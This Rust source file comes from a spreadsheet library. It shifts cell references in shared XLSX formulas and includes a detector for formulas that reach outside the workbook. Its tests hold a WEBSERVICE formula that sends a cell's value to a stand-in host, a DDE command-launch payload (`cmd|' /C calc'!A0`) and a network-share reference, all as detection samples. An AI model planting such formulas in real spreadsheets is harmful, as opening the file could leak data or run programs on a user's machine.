//! What the model needs to know about formula text before there is an engine.
//!
//! XLSX stores a block of similar formulas once ("shared formulas"): the first
//! cell has the text and the others only point at it. To show the formula of
//! any of those cells, the relative references in the first cell's text are
//! moved by the distance between the two cells. [`shift`] does that.

use crate::address::{MAX_COLUMNS, MAX_ROWS, column_index, column_name};

/// Move the relative cell references in `formula` by `rows` and `cols`.
/// Absolute parts (`$A$1`) stay; text in quotes, sheet names in quotes and
/// function names are left alone. A reference moved off the sheet becomes
/// `#REF!`, as Excel shows it.
pub fn shift(formula: &str, rows: i64, cols: i64) -> String {
    if rows == 0 && cols == 0 {
        return formula.to_owned();
    }
    let bytes = formula.as_bytes();
    let mut out = String::with_capacity(formula.len() + 8);
    let mut i = 0;
    while i < bytes.len() {
        let b = bytes[i];
        match b {
            b'"' | b'\'' => {
                // A string or a quoted sheet name; a doubled quote is an
                // escaped one.
                let start = i;
                i += 1;
                while i < bytes.len() {
                    if bytes[i] == b {
                        if bytes.get(i + 1) == Some(&b) {
                            i += 2;
                            continue;
                        }
                        i += 1;
                        break;
                    }
                    i += 1;
                }
                out.push_str(&formula[start..i]);
            }
            b'[' => {
                // Structured references and external workbook indices.
                let end = formula[i..].find(']').map_or(bytes.len(), |at| i + at + 1);
                out.push_str(&formula[i..end]);
                i = end;
            }
            b'$' | b'A'..=b'Z' | b'a'..=b'z' => {
                let start = i;
                let preceded = start > 0 && is_name_byte(bytes[start - 1]);
                let mut end = i;
                while end < bytes.len() && (is_name_byte(bytes[end]) || bytes[end] == b'$') {
                    end += 1;
                }
                let word = &formula[start..end];
                let called = bytes.get(end) == Some(&b'(');
                let qualified = bytes.get(end) == Some(&b'!');
                match (!preceded && !called && !qualified)
                    .then(|| parse_ref(word))
                    .flatten()
                {
                    Some(reference) => out.push_str(&reference.moved(rows, cols)),
                    None => out.push_str(word),
                }
                i = end;
            }
            _ => {
                // Multi-byte characters are copied whole.
                let len = formula[i..].chars().next().map_or(1, char::len_utf8);
                out.push_str(&formula[i..i + len]);
                i += len;
            }
        }
    }
    out
}

fn is_name_byte(b: u8) -> bool {
    b.is_ascii_alphanumeric() || b == b'_' || b == b'.' || b >= 0x80
}

struct Reference {
    col: u32,
    col_absolute: bool,
    row: u32,
    row_absolute: bool,
}

impl Reference {
    fn moved(&self, rows: i64, cols: i64) -> String {
        let col = if self.col_absolute {
            i64::from(self.col)
        } else {
            i64::from(self.col) + cols
        };
        let row = if self.row_absolute {
            i64::from(self.row)
        } else {
            i64::from(self.row) + rows
        };
        if !(0..i64::from(MAX_COLUMNS)).contains(&col) || !(0..i64::from(MAX_ROWS)).contains(&row) {
            return "#REF!".to_owned();
        }
        format!(
            "{}{}{}{}",
            if self.col_absolute { "$" } else { "" },
            column_name(col as u32),
            if self.row_absolute { "$" } else { "" },
            row + 1
        )
    }
}

/// `A1`, `$A1`, `A$1`, `$A$1`; nothing else.
fn parse_ref(word: &str) -> Option<Reference> {
    let (col_absolute, rest) = match word.strip_prefix('$') {
        Some(rest) => (true, rest),
        None => (false, word),
    };
    let letters = rest.bytes().take_while(u8::is_ascii_alphabetic).count();
    let col = column_index(&rest[..letters])?;
    let rest = &rest[letters..];
    let (row_absolute, digits) = match rest.strip_prefix('$') {
        Some(digits) => (true, digits),
        None => (false, rest),
    };
    if digits.is_empty() || !digits.bytes().all(|b| b.is_ascii_digit()) {
        return None;
    }
    let row: u32 = digits.parse().ok()?;
    (1..=MAX_ROWS).contains(&row).then_some(Reference {
        col,
        col_absolute,
        row: row - 1,
        row_absolute,
    })
}

/// Why a formula could reach outside the workbook once the file is opened
/// in Excel or LibreOffice, which would run it: `None` for one that cannot.
/// Our engine runs none of these, but the saved file would. Looked for
/// anywhere in the formula, string literals included, so the check errs on
/// the side of refusing.
pub fn reaches_outside(formula: &str) -> Option<&'static str> {
    // Newer functions are stored with a prefix (`_xlfn.WEBSERVICE`).
    let upper = formula
        .to_uppercase()
        .replace("_XLFN.", "")
        .replace("_XLWS.", "");
    const FUNCTIONS: &[(&str, &str)] = &[
        ("WEBSERVICE(", "WEBSERVICE fetches a web address"),
        ("FILTERXML(", "FILTERXML works on fetched data"),
        ("HYPERLINK(", "HYPERLINK opens an address when clicked"),
        ("RTD(", "RTD talks to another program"),
        ("CALL(", "CALL runs code from a library"),
        ("REGISTER.ID(", "REGISTER.ID loads code from a library"),
        ("IMPORTXML(", "IMPORTXML fetches a web address"),
        ("IMPORTDATA(", "IMPORTDATA fetches a web address"),
        ("IMPORTHTML(", "IMPORTHTML fetches a web address"),
        ("IMPORTFEED(", "IMPORTFEED fetches a web address"),
        ("IMPORTRANGE(", "IMPORTRANGE reads another spreadsheet"),
        ("IMAGE(", "IMAGE fetches a picture from an address"),
    ];
    for (name, why) in FUNCTIONS {
        // A name, not the end of a longer one (`MYCALL(`).
        let mut from = 0;
        while let Some(at) = upper[from..].find(name).map(|at| at + from) {
            let before = upper[..at].chars().next_back();
            if !before.is_some_and(|c| c.is_alphanumeric() || c == '_' || c == '.') {
                return Some(why);
            }
            from = at + name.len();
        }
    }
    if formula.contains('|') {
        return Some("a | is how DDE links to another program are written");
    }
    if formula.contains('[') || formula.contains(']') {
        return Some("[…] is how other workbooks are referred to");
    }
    if formula.contains("\\\\") || formula.contains("//") {
        return Some("it names a network share or a web address");
    }
    for scheme in ["HTTP:", "HTTPS:", "FILE:", "FTP:", "SMB:", "MAILTO:"] {
        if upper.contains(scheme) {
            return Some("it names an address outside the workbook");
        }
    }
    None
}

#[cfg(test)]
mod tests {
    use super::shift;

    #[test]
    fn relative_references_move_and_absolute_ones_stay() {
        assert_eq!(shift("A1+B2", 1, 0), "A2+B3");
        assert_eq!(shift("SUM(A1:A10)*$C$1", 2, 1), "SUM(B3:B12)*$C$1");
        assert_eq!(shift("$A1+A$1", 3, 3), "$A4+D$1");
        assert_eq!(shift("A1", 0, 0), "A1");
    }

    #[test]
    fn text_names_and_functions_are_left_alone() {
        assert_eq!(
            shift("IF(A1>0,\"B2 合计\",LOG10(A1))", 1, 0),
            "IF(A2>0,\"B2 合计\",LOG10(A2))"
        );
        assert_eq!(shift("'Q1 B2'!A1+Sheet2!B1", 1, 0), "'Q1 B2'!A2+Sheet2!B2");
        assert_eq!(
            shift("\"say \"\"A1\"\"\"&A1", 1, 0),
            "\"say \"\"A1\"\"\"&A2"
        );
        assert_eq!(
            shift("Table1[[#This Row],[A1]]+C3", 1, 0),
            "Table1[[#This Row],[A1]]+C4"
        );
        assert_eq!(
            shift("_xlfn.XLOOKUP(A1,売上!A:A,B1)", 1, 0),
            "_xlfn.XLOOKUP(A2,売上!A:A,B2)"
        );
        assert_eq!(shift("TRUE+A1", 1, 0), "TRUE+A2");
    }

    #[test]
    fn references_moved_off_the_sheet_become_ref_errors() {
        assert_eq!(shift("A1", -1, 0), "#REF!");
        assert_eq!(shift("XFD1", 0, 1), "#REF!");
    }

    #[test]
    fn formulas_that_reach_outside_are_found() {
        for formula in [
            "WEBSERVICE(\"https://x.example/?\"&A1)",
            "filterxml(B1,\"//a\")",
            "HYPERLINK(\"https://x.example\",\"go\")",
            "SUM([Other.xlsx]Sheet1!A1:A3)",
            "'\\\\host\\share\\[b.xlsx]S'!A1",
            "cmd|' /C calc'!A0",
            "\"http://x.example\"",
            "IMPORTXML(\"u\",\"x\")",
            "_xlfn.WEBSERVICE(A1)",
        ] {
            assert!(super::reaches_outside(formula).is_some(), "{formula}");
        }
        for formula in [
            "SUM(A1:A3)",
            "B2*C2+B3*C3",
            "MYCALL(1)",
            "IF(A1>0,\"yes\",\"no\")",
            "TEXT(A1,\"0.00\")",
        ] {
            assert_eq!(super::reaches_outside(formula), None, "{formula}");
        }
    }
}
